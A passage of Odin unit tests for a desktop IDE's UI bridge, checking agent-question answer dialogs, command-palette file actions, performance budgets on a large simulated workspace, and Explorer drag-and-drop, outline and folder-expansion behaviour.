			testing.expect_value(t, b.tree_state.focused, proof_id(tr, "choice:2", dlg))
			testing.expect(t, ui_bridge_live_event(&sapp.Event{type = .CHAR, char_code = 'j'}), "J must consume its typed character too")
			testing.expect(t, ui_bridge_live_event(&sapp.Event{type = .KEY_DOWN, key_code = .ENTER, modifiers = sapp.MODIFIER_SUPER}))
			testing.expect_value(t, proof_ran("action_item_answer"), 1)
		}
	}
	// No frame between picking and submitting: replace a queued choice, then
	// answer a fresh revision whose Submit button starts disabled. A new
	// question from the agent between keys must not inherit either answer.
	for i in 0 ..< 3 {
		queued := i != 1
		q := &pi.action_items[0]
		q.rev += 1
		q.status = queued ? .Answered_Pending : .Open
		q.answer_selected = make([dynamic]int, context.temp_allocator)
		if queued do append(&q.answer_selected, 1)
		s.version += 1
		ui_bridge_sync_views(&b, &s)
		proof_frame(t, &b, "updated question")
		tr := ui_bridge_tree(&b)
		if !testing.expect(t, proof_activate(&b, proof_id(tr, "answer", proof_find(tr, "q:7:q")))) do return
		proof_popup(t, &b, "reopen answer")
		tr = ui_bridge_tree(&b)
		dlg := proof_find(tr, "answer_dialog")
		if !testing.expect(t, dlg != 0) do return
		testing.expect_value(t, .Selected in tr.nodes[proof_find(tr, "choice:2", dlg)].flags, queued)
		testing.expect_value(t, .Disabled in tr.nodes[proof_find(tr, "submit", dlg)].flags, !queued)
		ui_tree_focus(&b.tree_state, proof_id(tr, "choice:1", dlg))
		if !queued do testing.expect(t, proof_ev(.KEY_DOWN, ._2))
		testing.expect(t, proof_ev(.KEY_DOWN, ._1))
		if i == 2 {
			q.rev += 1
			s.version += 1
			ui_bridge_sync_views(&b, &s)
		}
		testing.expect(t, ui_bridge_live_event(&sapp.Event{type = .KEY_DOWN, key_code = .ENTER, modifiers = sapp.MODIFIER_SUPER}))
		proof_frame(t, &b, "submitted answer")
		ui_bridge_drain(&b)
		if i == 2 {
			testing.expect_value(t, proof_ran("action_item_answer"), 3)
			break
		}
		testing.expect_value(t, proof_ran("action_item_answer"), i + 2)
		testing.expectf(t, slice.contains(proof_opened[:], fmt.tprintf("answer:7:q:%d:[0]", q.rev)), "revision %d: %v", q.rev, proof_opened[:])
	}
}

// File actions must target the visible Files tree, never the last selected
// local project behind a remote session, even if the tree changes after ⌘K.
@(test)
palette_files_visible_root :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	dir := proof_data_dir("paletteroot")
	defer proof_rm(dir)
	old, run := core.state, ui_bridge_action_run
	defer core.state, ui_bridge_action_run = old, run
	ui_bridge_action_run = proof_action_record
	defer toast_clear()
	core.state = proof_state()
	state.focus_widget = "palette"
	state.projects[0].cwd = dir
	cs := &state.open_sessions[1]
	cs.cwd = fmt.tprintf("%s/ui", dir)
	for mode in ([]string{"project", "home", "workspace", "selected", "remote"}) {
		state.current_session = mode == "selected" ? 0 : cs.id
		cs.home, cs.machine = mode == "home", mode == "remote" ? 7 : 0
		cs.agent, cs.project_id = mode == "workspace" ? .Files : .Pi, mode == "workspace" ? 0 : 1
		root := core.uv_files_root(state)
		testing.expect_value(t, root != "", mode != "remote")
		rows := ui_bridge_actions_json(state)
		for id in ([]string{"files_collapse_all", "files_refresh", "files_reveal_finder"}) {
			at := strings.index(rows, fmt.tprintf(`"id":%q`, id))
			if !testing.expect(t, at >= 0) do continue
			enabled := strings.contains(strings.split(rows[at:], "}", context.temp_allocator)[0], `"enabled":true`)
			cmd, ok := action_by_id(id).make()
			testing.expectf(t, enabled == ok && ok == (root != ""), "%s: %s", mode, id)
			#partial switch c in cmd {
			case core.Files_Collapse_All: testing.expect_value(t, c.root, root)
			case core.Reveal_In_Finder: testing.expect_value(t, c.path, root)
			}
		}
	}
	cs.machine = 0
	args := make(json.Object, context.temp_allocator)
	args["root"] = json.String(core.uv_files_root(state))
	state.current_session = 0
	b: UI_Host_Bridge
	for id in ([]string{"files_collapse_all", "files_refresh", "files_reveal_finder"}) {
		toast_clear()
		ui_bridge_native(&b, id, args)
		testing.expect(t, strings.contains(toast.text, "changed"), "stale checkout explained")
	}
	testing.expect_value(t, len(proof_actions_ran), 0)
}

when ODIN_TEST {
	// Measure one in-memory state transition, not the latency of a launch or filesystem scan.
	// Use the window's real State (actions read it) and an already completed 500-file listing.
	@(test)
	ui_large_desk_clicks :: proc(t: ^testing.T) {
		if !proof_setup(t) do return
		dir := proof_data_dir("large-desk")
		defer proof_rm(dir)
		root := core.fs_real(dir)
		a := context.temp_allocator
		old, old_lists := state^, core.fs_model.files
		defer state^, core.fs_model.files = old, old_lists
		core.fs_model.files = make(map[string]core.File_List, a)
		files := make([]string, 500, a)
		for &name, i in files do name = fmt.tprintf("module-%03d.odin", i)
		core.fs_model.files[root] = {list = files, revision = 1}
		s := state
		s^ = proof_state()
		s.pending_confirmations = {}
		s.projects[0].cwd, s.open_sessions[1].cwd = root, root
		for i in 2 ..= 30 do append(&s.projects, core.Project{id = u64(i), label = fmt.tprintf("Project %d", i), cwd = fmt.tprintf("/tmp/project-%d", i)})
		s.projects[29].group = .Chats
		s.chats = make([dynamic]core.Session, a)
		for i in 0 ..< 300 do append(&s.chats, core.Session{id = fmt.tprintf("chat-%d", i), title = fmt.tprintf("Conversation %d", i), modified = time.unix(i64(i + 1), 0)})
		for i in 2 ..< 61 {
			id := u64(i + 100)
			o := core.Open_Session{id = id, title = fmt.tprintf("Session %d", i), active_tab = id, project_id = u64(1 + i/2), shown_at = i64(i) * 1_000_000_000}
			o.tabs = make([dynamic]core.Tab, a)
			append(&o.tabs, core.Tab{id = id, kind = core.Pi_Tab{}, title = "pi", status = .Running, agent = .Working})
			append(&s.open_sessions, o)
		}
		launch := pop(&s.open_sessions)
		b: UI_Host_Bridge
		defer ui_bridge_destroy(&b)
		if !proof_open(t, &b, s, dir) do return
		s.focus_widget = "palette"
		for sel in core.UI_VIEW_SELECTORS {
			start := core.thread_cpu_now()
			size := 0
			for _ in 0 ..< 5 {
				text, _ := core.ui_view_json(s, sel, {web = sel == "actions"})
				size = len(text)
			}
			cold := time.duration_microseconds(core.thread_cpu_since(start))/5
			view := core.Ui_View_Scope{cache = &b.views, web = sel == "actions"}
			core.ui_view_json(s, sel, view)
			view.timed = true
			start = core.thread_cpu_now()
			for _ in 0 ..< 5 do core.ui_view_json(s, sel, view)
			fmt.printfln("PERF selector %s %.1f us uncached %.1f us warm %d bytes", sel, cold, time.duration_microseconds(core.thread_cpu_since(start))/5, size)
		}
		// The cached projection of availability and title must agree with the
		// actions' native makers. Probe these outside the measured frame.
		actions, err := json.parse_string(ui_bridge_actions_json(s), allocator = a)
		if !testing.expect(t, err == nil) do return
		rows := actions.(json.Object)["items"].(json.Array)
		fmt.printfln("PERF native palette %d rows", len(rows))
		for row in rows {
			r := row.(json.Object)
			id := string(r["id"].(json.String))
			if id != "restart_updated_pi" && id != "prev_session" && id != "next_session" && !strings.has_prefix(id, "session_") do continue
			action := action_by_id(id)
			_, ok := action.make()
			testing.expect_value(t, bool(r["enabled"].(json.Boolean)), ok)
			if action.detail != nil do testing.expect_value(t, string(r["detail"].(json.String)), action.detail())
		}
		start := core.thread_cpu_now()
		for _ in 0 ..< 10 do ui_bridge_actions_json(s)
		core.perf_expect(t, "native actions x10", core.thread_cpu_since(start), 25*time.Millisecond)
		for name in ([]string{"cmd-k", "cmd-p", "cmd-n", "project", "tab", "launch", "chats", "files"}) {
			times: [5]time.Duration
			for &took, trial in times {
				s.layout.left_tab, s.focus_widget = .Sessions, ""
				s.selected_project, s.current_session, s.open_sessions[1].focused_pane, s.open_sessions[1].active_tab = 1, 5, 1, 7
				if len(s.open_sessions) > 60 do pop(&s.open_sessions)
				s.version += 1
				ui_bridge_sync_views(&b, s)
				proof_frame(t, &b, "before click")
				switch name {
				case "cmd-k": s.focus_widget = "palette"
				case "cmd-p": s.focus_widget = "palette:open_file"
				case "cmd-n": s.focus_widget = "picker:new"
				case "project": s.selected_project, s.current_session = 2, 102
				case "tab": s.open_sessions[1].focused_pane, s.open_sessions[1].active_tab = 2, 8
				case "launch": append(&s.open_sessions, launch); s.current_session = launch.id
				case "chats": s.focus_widget = "picker:chats"
				case "files": s.layout.left_tab = .Files
				}
				s.version += 1
				lua.ui_render_samples = make(map[string]lua.UI_Render_Sample, a)
				gen := b.host.profiles[0].gen
				start := core.thread_cpu_now()
				changed := ui_bridge_sync_views(&b, s, timed = true)
				sync := core.thread_cpu_since(start)
				msg := uilua.profile_patch(&b.host, 0, gen)
				if msg == "" do msg = uiir.encode_full(ui_bridge_tree(&b), a)
				took = core.thread_cpu_since(start)
				proof_frame(t, &b, name)
				frame := core.thread_cpu_since(start) - took
				if trial == 0 {
					if name == "cmd-k" do core.perf_expect(t, "first palette frame", sync+frame, 45*time.Millisecond, core.PERF_GATE_USER)
					for id, v in lua.ui_render_samples do fmt.printfln("PERF lua %s %s %d %.1f %.1f %.1f us", name, id, v.calls, time.duration_microseconds(v.select), time.duration_microseconds(v.render), time.duration_microseconds(v.walk))
					fmt.printfln("PERF click %s sync %v wire %v (%d bytes) frame %v", name, sync, took-sync, len(msg), frame)
				}
				lua.ui_render_samples = nil
				testing.expectf(t, changed && b.host.late_failures == 0, "%s: %v", name, b.host.diags[:])
				if name == "cmd-k" do testing.expect(t, proof_find(ui_bridge_tree(&b), "results") != 0)
			}
			slice.sort(times[:])
			budget := name == "files" ? 90 : name == "cmd-n" ? 20 : 45
			core.perf_expect(t, name, times[2], time.Duration(budget)*time.Millisecond, core.PERF_GATE_USER)
		}
		// Components not mounted by any of those clicks still get a timed pass over
		// the same large desk. Use a fresh instance so no real component state changes.
		proof_focus(t, &b, s, "palette")
		h := &b.host
		h.bundled_view = true
		defer h.bundled_view = false
		lua.ui_render_samples = make(map[string]lua.UI_Render_Sample, a)
		defer lua.ui_render_samples = nil
		for &c in h.cur.components {
			vm := h.cur.vms[c.vm]
			key := fmt.tprintf("benchmark:%s", c.id)
			if c.has_state do testing.expect_value(t, lua.ui_vm_state_init(vm, c.module, key, "", 0, a), "")
			frag, err, _ := lua.ui_vm_render(vm, {module = c.module, component = c.id, provider = c.provider, trust = c.trust, file = c.file, tokens = h.cur.tokens, state_key = key})
			if !testing.expectf(t, err == "", "%s: %s", c.id, err) {delete(err); continue}
			uiir.tree_destroy(&frag)
			v := lua.ui_render_samples[c.id]
			fmt.printfln("PERF component %s %.1f %.1f %.1f us", c.id, time.duration_microseconds(v.select), time.duration_microseconds(v.render), time.duration_microseconds(v.walk))
		}
		testing.expect_value(t, len(lua.ui_render_samples), len(h.cur.components))
	}
}

// Finder and Option-drag must reach the displayed tree, not the workspace fallback.
@(test)
explorer_drop_targets :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	b: UI_Host_Bridge
	if !testing.expect(t, ui_bridge_init(&b, {ui_dir = PROOF_UI_DIR, run = proof_run})) do return
	defer ui_bridge_destroy(&b)
	old := ui_bridge_live
	ui_bridge_live = &b
	defer ui_bridge_live = old
	s := proof_state()
	clear(&s.pending_confirmations)
	s.layout.left_tab = .Files
	ordered_remove(&s.open_sessions[1].tabs, 1)
	s.open_sessions[1].ide = {}
	s.open_sessions[1].active_tab = 0
	ui_bridge_sync_views(&b, &s)
	assert(uilua.host_set_view(&b.host, "files", `{"left_tab":"files","root":"/p","visible":[{"path":"/p/src","name":"src","dir":true},{"path":"/p/a.md","name":"a.md"}]}`))
	uilua.host_update(&b.host)
	proof_frame(t, &b, "Files")
	proof_frame(t, &b, "Files settled")
	point :: proc(t: ^testing.T, b: ^UI_Host_Bridge, key: string) -> [2]f32 {
		box, found := proof_box(b, proof_id(ui_bridge_tree(b), key))
		testing.expectf(t, found && box.z > 0 && box.w > 0, "%s: %v", key, box)
		return {box.x + box.z / 2, box.y + box.w / 2}
	}
	for key in ([]string{"dir:src", "path:a.md", "project_root"}) {
		p := point(t, &b, key)
		testing.expectf(t, ui_bridge_drop_files(p.x, p.y, {"/tmp/a", "/tmp/b"}), "drop on %s", key)
		proof_frame(t, &b, "one confirmation")
		tree := ui_bridge_tree(&b)
		if !testing.expect(t, proof_find(tree, "confirm_copy") != 0 && proof_find(tree, "confirm_move") == 0 && len(proof_runs) == 0, key) do return
		testing.expect(t, proof_click(&b, proof_id(tree, "cancel_drop")))
		proof_frame(t, &b, "cancel")
	}
	for alt in ([]bool{false, true}) {
		src, dst := point(t, &b, "path:a.md"), point(t, &b, "dir:src")
		ui_bridge_pointer(&b, .Down, src.x, src.y)
		ui_bridge_pointer(&b, .Move, dst.x, dst.y)
		ui_bridge_pointer(&b, .Up, dst.x, dst.y, mods = alt ? sapp.MODIFIER_ALT : 0)
		proof_frame(t, &b, "row drag")
		tree := ui_bridge_tree(&b)
		testing.expect(t, proof_find(tree, "confirm_copy") != 0 && (proof_find(tree, "confirm_move") == 0) == alt, "Option copies")
		testing.expect(t, proof_click(&b, proof_id(tree, "cancel_drop")))
		proof_frame(t, &b, "cancel")
	}
	// The empty editor owns the call to action and centres it in the remaining pane.
	{
		tree := ui_bridge_tree(&b)
		cmds := proof_frame(t, &b, "empty editor")
		editor, _ := proof_box(&b, proof_id(tree, "editor_empty"))
		centred := false
		for i in 0 ..< cmds.length {
			rc := clay.RenderCommandArray_Get(&cmds, i)
			if rc.commandType != .Text do continue
			text := rc.renderData.text.stringContents
			if !strings.has_prefix(string(text.chars[:text.length]), "Choose a file") do continue
			r := rc.boundingBox
			centred = abs(r.x + r.width/2 - editor.x - editor.z/2) <= 1
		}
		testing.expect(t, centred, "centre the drawn hint, not just the full-width text box")
		open, found := proof_box(&b, proof_id(tree, "open_file", proof_find(tree, "editor_empty")))
		testing.expectf(t, found && open.z > 0 && abs(open.x + open.z/2 - editor.x - editor.z/2) <= 1 &&
		                abs(open.y + open.w/2 - editor.y - editor.w/2) < 48, "open %v centred in %v", open, editor)
	}
	p := point(t, &b, "editor_empty")
	testing.expect(t, ui_bridge_drop_files(p.x, p.y, {"/p/a.md"}))
	testing.expect(t, proof_ran("open_file") == 1 && proof_ran("open_workspace") == 0)
	assert(uilua.host_set_view(&b.host, "panes", `{"sessions":[{"session":5,"ide":{"active":7,"focused":2,"panes":[{"id":2,"active":7,"kind":"editor"}]}}]}`))
	assert(uilua.host_set_view(&b.host, "tabs", `{"items":[{"session":5,"id":7,"pane":2,"kind":"editor","title":"a.md"}]}`))
	assert(uilua.host_set_view(&b.host, "docs", `{"items":[{"session":5,"tab":7,"doc":8,"name":"a.md","kind":"editor"}]}`))
	uilua.host_update(&b.host)
	proof_frame(t, &b, "editor")
	p = point(t, &b, "editor")
	{
		prev := state^
		state^ = s
		defer state^ = prev
		b.cfg.run = proc(cmd: core.Command) -> core.Result {
			proof_run(cmd)
			return core.fail("not openable")
		}
		testing.expect(t, ui_bridge_drop_files(p.x, p.y, {#directory}))
		testing.expect_value(t, len(proof_runs), 1) // a folder does nothing
		testing.expect(t, ui_bridge_drop_files(p.x, p.y, {"/p/b.md"}))
		testing.expectf(t, len(proof_runs) == 2 && proof_runs[1] == "open_file", "refused open never moves focus: %v", proof_runs[:])
	}
	p = point(t, &b, "path:a.md")
	ui_bridge_pointer(&b, .Down, p.x, p.y, 1)
	ui_bridge_pointer(&b, .Up, p.x, p.y, 1)
	proof_popup(t, &b, "row menu")
	tree := ui_bridge_tree(&b)
	menu := proof_find(tree, "file_menu")
	testing.expect(t, menu != 0 && tree.nodes[menu].kind == .Menu && proof_find(tree, "markdown", menu) != 0 && proof_find(tree, "file_form") == 0)
}

// At the editor's symbol limit, rendering the outline must not exhaust the
// per-component node budget and drop the restored IDE strip (editor-2).
@(test)
explorer_large_outline :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	SYMBOLS_MAX :: 2000 // editor_symbols.odin
	cp := core.Ui_Control_Plane{outline = make([]core.Ui_Outline_Symbol, SYMBOLS_MAX, context.temp_allocator)}
	for &sym, i in cp.outline do sym = {name = fmt.tprintf("f%d", i), line = i + 1, kind = "function"}
	for owner in ([]string{"deckhand.ide", "deckhand.inspector"}) {
		s := proof_state()
		clear(&s.pending_confirmations)
		s.layout.left_tab = .Files
		if owner == "deckhand.inspector" {
			// a Markdown tab is a Session tab (panes.odin ide_tab): its outline beside the session strip
			s5 := &s.open_sessions[1]
			s5.tabs[1].kind, s5.tabs[1].pane = core.Markdown_Tab{}, 2
			s5.panes[1].active, s5.focused_pane, s5.active_tab = 8, 2, 8
			s5.ide = {}
			s.layout.left_tab = .Sessions
		}
		b: UI_Host_Bridge
		defer ui_bridge_destroy(&b)
		if !proof_open(t, &b, &s, "") do return
		if owner == "deckhand.ide" {
			tree := ui_bridge_tree(&b)
			testing.expect(t, proof_activate(&b, proof_id(tree, "outline", proof_find(tree, "doc_bar"))))
		}
		s.version += 1
		ui_bridge_sync_views(&b, &s, &cp)
		proof_frame(t, &b, "large outline")
		tree := ui_bridge_tree(&b)
		root := proof_find(tree, owner)
		testing.expectf(t, root != 0 && proof_find(tree, "tab:8") != 0 && proof_find(tree, fmt.tprintf("symbol:%d", SYMBOLS_MAX), root) != 0,
		                "%s outline and tab survive: %v", owner, b.host.diags[:])
	}
}

// A selection must not steal pointer hits from the editor beyond the divider.
@(test)
explorer_selection_bounds :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	s := proof_state()
	clear(&s.pending_confirmations)
	s.layout.left_tab = .Files
	s.open_sessions[1].ide = {}
	s.open_sessions[1].active_tab = 0
	if !proof_open(t, &b, &s, "") do return
	// The Files-nested scene expands twelve rows and records an undoable copy.
	// Its last folder must still be selectable below the Retry row.
	rows := strings.builder_make(context.temp_allocator)
	strings.write_string(&rows, `{"left_tab":"files","root":"/p","explorer_undo":1,"visible":[{"path":"/p/pi-claude-bridge","name":"pi-claude-bridge","dir":true}`)
	for i in 1 ..< 12 do fmt.sbprintf(&rows, `,{{"path":"/p/%d","name":"%d","dir":true}}`, i, i)
	strings.write_string(&rows, `]}`)
	assert(uilua.host_set_view(&b.host, "files", strings.to_string(rows)))
	uilua.host_update(&b.host)
	proof_frame(t, &b, "Explorer")
	if !testing.expect(t, proof_click(&b, proof_id(ui_bridge_tree(&b), "dir:pi-claude-bridge"))) do return
	original := font_config
	defer fonts_apply(original, 1)
	for scale in ([]f32{1, 1.3, 1.5}) {
		cfg := original
		cfg.ui_pt, cfg.ui_small_pt = 13 * scale, 11 * scale
		if !testing.expect(t, fonts_apply(cfg, 1)) do return
		if scale == 1 {
			proof_frame(t, &b, "selection and undo", width = 1400, height = 860)
			tree := ui_bridge_tree(&b)
			view, _ := proof_box(&b, proof_id(tree, "project_scroll"))
			last, shown := proof_box(&b, proof_id(tree, "dir:11"))
			testing.expectf(t, shown && last.y + last.w <= view.y + view.w, "last folder %v visible in %v", last, view)
		}
		for width in ([]f32{1440, 1024, 900}) {
			if uilua.host_set_width(&b.host, int(width)) do uilua.host_update(&b.host)
			proof_frame(t, &b, "selected folder", width = width, height = width == 900 ? 600 : PROOF_H)
			tree := ui_bridge_tree(&b)
			explorer := proof_find(tree, "explorer")
			bounds, shown := proof_box(&b, tree.nodes[explorer].id)
			if !testing.expect(t, shown && bounds.z > 0, "Explorer visible") do return
			for key in ([]string{"filter", "new_file", "new_folder", "refresh", "show_ignored", "selected", "file_actions", "trash", "deselect", "cut", "copy", "duplicate"}) {
				r, found := proof_box(&b, proof_id(tree, key, explorer))
				testing.expectf(t, found && r.z > 0 && r.x >= bounds.x && r.x + r.z <= bounds.x + bounds.z + 0.5 &&
				                (scale > 1 || r.y + r.w <= bounds.y + bounds.w + 0.5),
				                "%v× at %v: %s %v inside %v", scale, width, key, r, bounds)
			}
		}
	}
}

// The in-process window renders its own replica, not the core's State. Drive the real
// bridge and link so a file index masquerading as the Explorer cannot pass this test.
@(test)
explorer_native_folding :: proc(t: ^testing.T) {
	context.allocator = core.tk_state(t)
	if !proof_setup(t) do return
	home := core.tk_dir(t, "explorer-fold")
	core.tk_env(t, "HOME", home)
	core.tk_home(t, home)
	root := fmt.tprintf("%s/project", home)
	assert(core.tk_write(fmt.tprintf("%s/src/nested/file.txt", root)))
	assert(os.make_directory(fmt.tprintf("%s/empty", root)) == nil) // absent from the index
	core.fs_project_files(root) // the palette index is warm, including the nested file
	tl_host_off()
	defer tl_host_on()
	old_state, old_client, old_bridge := state, client, ui_bridge_live
	defer state, client, ui_bridge_live = old_state, old_client, old_bridge
	for route in ([]string{"mode", "picker", "restore", "open_saved", "open_fresh"}) {
		core.tk_reset()
		chooser := strings.has_prefix(route, "open_")
		core.tk_shell_session(chooser ? home : root)
		if chooser {
			inject_at(&core.state.projects, 0, core.Project{id = 2, group = .Projects, cwd = strings.clone(root), label = strings.clone("Second"), name = strings.clone("Second")})
			if route == "open_saved" {
				saved := core.Open_Session{id = 20, project_id = 2, cwd = strings.clone(root), agent = .Files, active_tab = 21}
				append(&saved.tabs, core.Tab{id = 21, kind = core.Editor_Tab{path = fmt.aprintf("%s/src/nested/file.txt", root)}, title = strings.clone("file.txt"), status = .Running})
				core.session_panes_init(&saved)
				append(&core.state.open_sessions, saved)
			}
		}
		if route == "restore" {
			core.state.layout.left_tab = .Files
			saved := core.workspace_json()
			core.tk_reset()
			assert(core.workspace_restore(saved) == "")
		}
		client = {}
		client_attach()
		defer {
			core.core_detach_window()
			core.replica_free(&client.replica, deferred_allocator(&client.deferred))
			deferred_release(&client.deferred)
			deferred_release(&client.deferred)
			for r in client.deferred.retired do delete(r)
			delete(client.results)
			delete(client.facts_sent)
			delete(client.tab_facts_sent)
		}
		b: UI_Host_Bridge
		ui_bridge_live = &b
		if !testing.expect(t, client.attached && ui_bridge_init(&b, {ui_dir = PROOF_UI_DIR})) do return
		defer ui_bridge_destroy(&b)
		frame :: proc(t: ^testing.T, b: ^UI_Host_Bridge, route: string) -> ^uiir.Tree {
			core.inbox_drain()
			core.window_link_flush()
			ui_bridge_sync_views(b, state)
			testing.expectf(t, state.version == core.state.version, "%s: window %d, core %d", route, state.version, core.state.version)
			proof_frame(t, b, route)
			proof_frame(t, b, route)
			return ui_bridge_tree(b)
		}
		tr := frame(t, &b, route)
		if chooser {
			// The menu key and palette must not open a native modal loop in this proof.
			open := action_by_id(menubar_key_action(.O, sapp.MODIFIER_SUPER))
			if !testing.expect(t, open != nil && open.id == "open_folder" && !open.pick_folder) do continue
			action_run(open.id)
			tr = frame(t, &b, route)
			ui_bridge_live_layout(PROOF_W, PROOF_H)
			if route == "open_saved" {
				old_run := ui_bridge_action_run
				ui_bridge_action_run = proof_action_record
				testing.expect(t, proof_ev(.KEY_DOWN, .ENTER))
				ui_bridge_action_run = old_run
				testing.expect(t, slice.contains(proof_actions_ran[:], "open_folder_browse"))
			} else do testing.expect(t, proof_find(tr, "open_folder") != 0 && proof_ev(.KEY_DOWN, .ESCAPE))
			tr = frame(t, &b, route)
			ui_bridge_live_layout(PROOF_W, PROOF_H)
			testing.expect_value(t, proof_find(tr, "open_folder"), 0)
			if route == "open_saved" {
				action_run(menubar_key_action(.N, sapp.MODIFIER_SUPER))
				frame(t, &b, route)
				testing.expect(t, ui_bridge_live_event(&sapp.Event{type = .KEY_DOWN, key_code = ._5, modifiers = sapp.MODIFIER_SUPER}))
			} else {
				ui_do(core.Set_Focus{"palette"})
				tr = frame(t, &b, route)
				ok, why := uilua.host_event(&b.host, b.cfg.profile, proof_id(tr, "query"), "change", `{"value":"Open in IDE"}`)
				testing.expect(t, ok, why)
				uilua.host_update(&b.host)
				proof_frame(t, &b, route)
				testing.expect(t, proof_click(&b, proof_id(ui_bridge_tree(&b), "action:open_folder")))
			}
			tr = frame(t, &b, route)
			dialog := proof_find(tr, "open_folder")
			if !testing.expect(t, dialog != 0 && state.focus_widget == "picker:open_folder") do continue
			ui_bridge_live_layout(PROOF_W, PROOF_H)
			testing.expect_value(t, b.tree_state.focused, proof_id(tr, "filter", dialog))
			if route == "open_saved" {
				for ch in "Sec" do testing.expect(t, proof_ev(.CHAR, ch = ch))
			} else {
				for _ in 0 ..< 2 do testing.expect(t, proof_ev(.KEY_DOWN, .DOWN))
				testing.expect_value(t, b.tree_state.focused, proof_id(tr, "project:2", dialog))
			}
			testing.expect(t, proof_ev(.KEY_DOWN, .ENTER))
			ui_bridge_live_layout(PROOF_W, PROOF_H)
		} else if route == "picker" {
			testing.expect(t, proof_click(&b, proof_id(tr, "project_name")))
			tr = frame(t, &b, route)
			picker := proof_find(tr, "deckhand.picker")
			testing.expect(t, picker != 0 && proof_click(&b, proof_id(tr, "ide", picker)), "pick IDE")
		} else if route == "mode" do testing.expect(t, proof_click(&b, proof_id(tr, "mode:ide")))
		tr = frame(t, &b, route)
		if chooser {
			testing.expect(t, state.layout.left_tab == .Files && state.selected_project == 2 && state.focus_widget == "")
			testing.expect_value(t, state.current_session, route == "open_saved" ? 20 : 0)
			testing.expect_value(t, len(state.open_sessions), route == "open_saved" ? 2 : 1)
			testing.expect(t, state.open_sessions[0].tabs[0].status == .Exited)
			if route == "open_saved" do testing.expect(t, core.cur().active_tab == 21 && proof_find(tr, "tab:21") != 0)
		}
		testing.expectf(t, proof_find(tr, "dir:empty") != 0, "%s: live Explorer includes empty folders", route)
		for step in ([]struct {input: string, open: bool}{{"initial", false}, {"click", true}, {"click", false}, {"right", true}, {"right", true}, {"left", false}, {"left", false}}) {
			folder := proof_find(tr, "dir:src")
			if !testing.expectf(t, folder != 0, "%s: Explorer folder", route) do break
			if step.input == "click" {
				// The node's box includes its descendants; click the label row itself.
				r, ok := uit_box(uit_elem(&b.tree_state, folder, .Label))
				assert(ok)
				ui_bridge_pointer(&b, .Down, r.x+r.z/2, r.y+r.w/2)
				testing.expect(t, ui_bridge_pointer(&b, .Up, r.x+r.z/2, r.y+r.w/2))
			} else if step.input != "initial" do testing.expect(t, proof_ev(.KEY_DOWN, step.input == "left" ? .LEFT : .RIGHT))
			tr = frame(t, &b, route)
			nested := proof_find(tr, "dir:src/nested", proof_find(tr, "dir:src")) != 0
			testing.expectf(t, nested == step.open && proof_find(tr, "path:src/nested/file.txt") == 0, "%s %v: only the immediate child follows expansion", route, step)
			testing.expectf(t, core.files_is_open(fmt.tprintf("%s/src", root)) == step.open, "%s %v: saved expansion", route, step)
		}
	}
}

// Exercise the bundled Explorer through native input, with a terminal active.
@(test)
explorer_project_keys :: proc(t: ^testing.T) {
	context.allocator = core.tk_state(t)
	if !proof_setup(t) do return
	dir := core.tk_dir(t, "explorer-keys")
	core.tk_shell_session(dir)
	assert(core.run_command(core.Set_Left_Tab{tab = .Files}, {kind = .UI}).ok)
	file := fmt.tprintf("%s/a.txt", dir)
	assert(core.tk_write(file, "text") && core.tk_write(fmt.tprintf("%s/sub/b", dir)))
	b: UI_Host_Bridge
	if !testing.expect(t, ui_bridge_init(&b, {ui_dir = PROOF_UI_DIR, run = proof_run})) do return
	defer ui_bridge_destroy(&b)
	old, old_os, clicks := ui_bridge_live, win_os, app.clicks
	ui_bridge_live = &b
	defer ui_bridge_live, win_os, app.clicks = old, old_os, clicks
	defer toast_clear()
	win_os.set_clipboard = proc(text: string) {append(&proof_opened, strings.clone(text, context.temp_allocator))}
	ui_bridge_sync_views(&b, state, &core.Ui_Control_Plane{explorer = true})
	proof_frame(t, &b, "Explorer")
	proof_frame(t, &b, "settled")
	row := proof_id(ui_bridge_tree(&b), "path:a.txt")
	folder := proof_id(ui_bridge_tree(&b), "dir:sub")
	box, found := proof_box(&b, row)
	if !testing.expect(t, found && folder != 0, "project rows") do return
	app.clicks = 1
	testing.expect(t, proof_click(&b, row))
	proof_frame(t, &b, "selected")
	app.clicks = 2
	ui_bridge_pointer(&b, .Down, box.x+10, box.y+box.w/2)
	ui_bridge_pointer(&b, .Up, box.x+10, box.y+box.w/2)
	testing.expect(t, proof_ran("open_file") == 2, "second click on the same spot opens permanently before the preview id arrives")
	app.clicks = 1
	// A new preview can arrive between clicks. Its entry in Open files
	// must not push another row underneath the stationary pointer.
	assert(uilua.host_set_view(&b.host, "docs", `{"items":[{"session":10,"tab":19,"doc":1,"name":"other.txt"}]}`))
	uilua.host_update(&b.host)
	proof_frame(t, &b, "one document")
	box, _ = proof_box(&b, row)
	testing.expect(t, proof_click(&b, row))
	assert(uilua.host_set_view(&b.host, "docs", `{"items":[{"session":10,"tab":19,"doc":1,"name":"other.txt"},{"session":10,"tab":20,"doc":2,"name":"a.txt","preview":true}]}`))
	assert(uilua.host_set_view(&b.host, "files", fmt.tprintf(`{{"left_tab":"files","root":"%s","visible":[{{"path":"%s/sub","name":"sub","dir":true}},{{"path":"%s","name":"a.txt","preview_tab":20}}]}}`, dir, dir, file)))
	uilua.host_update(&b.host)
	proof_frame(t, &b, "preview arrived")
	app.clicks = 2
	ui_bridge_pointer(&b, .Down, box.x+10, box.y+box.w/2)
	ui_bridge_pointer(&b, .Up, box.x+10, box.y+box.w/2)
	testing.expect(t, proof_ran("keep_tab") == 1, "keep the new preview under the second click")
	app.clicks = 1
	key :: proc(t: ^testing.T, b: ^UI_Host_Bridge, key: sapp.Keycode) {
		testing.expectf(t, ui_bridge_live_event(&sapp.Event{type = .KEY_DOWN, key_code = key, modifiers = key == .SPACE ? 0 : sapp.MODIFIER_SUPER}), "Explorer takes %v", key)
		if key == .V do testing.expect(t, ui_bridge_live_event(&sapp.Event{type = .CLIPBOARD_PASTED}), "no second paste in the active terminal")
		proof_frame(t, b, "key")
	}
	// No file clipboard yet: consume both events, even with an active shell.
	key(t, &b, .V)
	testing.expect_value(t, proof_ran("fs_copy"), 0)
	// Rename an actual file and undo it with focus on a tree row, not Undo.
	b.cfg.run = proc(cmd: core.Command) -> core.Result {return core.run_command(cmd, {kind = .UI})}
	from, to := fmt.tprintf("%s/sub/b", dir), fmt.tprintf("%s/sub/c", dir)
